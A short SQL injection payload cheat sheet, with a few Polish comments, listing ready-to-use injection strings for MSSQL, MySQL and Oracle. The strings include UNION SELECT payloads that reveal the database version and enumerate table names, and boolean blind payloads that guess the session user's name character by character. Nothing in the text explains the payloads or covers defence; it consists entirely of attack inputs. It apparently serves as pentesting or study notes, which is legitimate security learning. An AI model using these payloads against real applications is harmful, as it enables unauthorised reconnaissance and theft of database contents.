--MSSQL
' UNION SELECT 1, @@VERSION, NULL, NULL;--
'
UNION
SELECT NULL, table_name, NULL, NULL
FROM information_schema.tables;
--
' AND ASCII(SUBSTRING(SYSTEM_USER,1,1))=115;-- 
--MySQL
'
UNION
SELECT NULL, VERSION(), NULL, NULL;
--
' UNION SELECT NULL, table_name, NULL, NULL FROM information_schema.tables;--
'
AND ASCII(SUBSTRING(USER (), 1, 1)) = 114;
-- (czy 'r' jak 'root')
--Oracle
' UNION SELECT 1, banner, NULL, NULL FROM v$version WHERE ROWNUM=1--
'
UNION
SELECT 1, table_name, NULL, NULL
FROM all_tables
WHERE
    ROWNUM < 10;
--
' AND ASCII(SUBSTR(SYS_CONTEXT('USERENV','SESSION_USER'),1,1))=83--  (czy 'S' jak 'SYSTEM')